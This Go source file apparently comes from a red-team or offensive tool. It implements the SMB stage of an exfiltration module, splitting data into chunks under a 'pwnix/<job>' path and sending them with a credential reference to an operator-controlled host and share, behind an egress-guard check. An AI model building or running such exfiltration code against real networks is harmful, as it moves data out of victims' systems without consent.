package exfil

import (
	"context"
	"errors"
)

type SMBPacket struct {
	Host          string
	Share         string
	Path          string
	CredentialRef string
	Frame         []byte
}

type SMBResponse struct {
	Accepted bool
}

type SMBSender interface {
	SendSMB(ctx context.Context, req SMBPacket) (SMBResponse, error)
}

type SMBTransport struct {
	Guard  EgressGuard
	Sender SMBSender
}

func NewSMBTransport(guard EgressGuard, sender SMBSender) (*SMBTransport, error) {
	if guard == nil || sender == nil {
		return nil, errors.New("exfil: SMB transport requires guard and sender")
	}
	return &SMBTransport{Guard: guard, Sender: sender}, nil
}

func (t *SMBTransport) Send(ctx context.Context, dest OperatorDestination, jobID string, chunkIndex int, frame []byte) error {
	if t == nil || t.Guard == nil || t.Sender == nil {
		return errors.New("exfil: SMB transport is not configured")
	}
	if err := checkEgressGuard(ctx, t.Guard); err != nil {
		return err
	}
	if dest.Channel != ChannelSMB {
		return ErrDestinationUnknown
	}
	if err := dest.Validate(); err != nil {
		return err
	}
	if len(frame) == 0 || len(frame) > maxTransferFrameBytes {
		return ErrExfilSize
	}
	path := dest.Path
	if path == "" {
		path = "pwnix/" + jobID + "/chunk-" + itoa(chunkIndex) + ".bin"
	} else {
		path = path + "/" + jobID + "/chunk-" + itoa(chunkIndex) + ".bin"
	}
	resp, err := t.Sender.SendSMB(ctx, SMBPacket{
		Host: dest.SMBHost, Share: dest.SMBShare, Path: path,
		CredentialRef: dest.CredentialRef, Frame: frame,
	})
	if err != nil {
		return err
	}
	if !resp.Accepted {
		return ErrTransportStatus
	}
	return nil
}

func itoa(v int) string {
	if v == 0 {
		return "0"
	}
	neg := v < 0
	if neg {
		v = -v
	}
	var buf [20]byte
	i := len(buf)
	for v > 0 {
		i--
		buf[i] = byte('0' + v%10)
		v /= 10
	}
	if neg {
		i--
		buf[i] = '-'
	}
	return string(buf[i:])
}
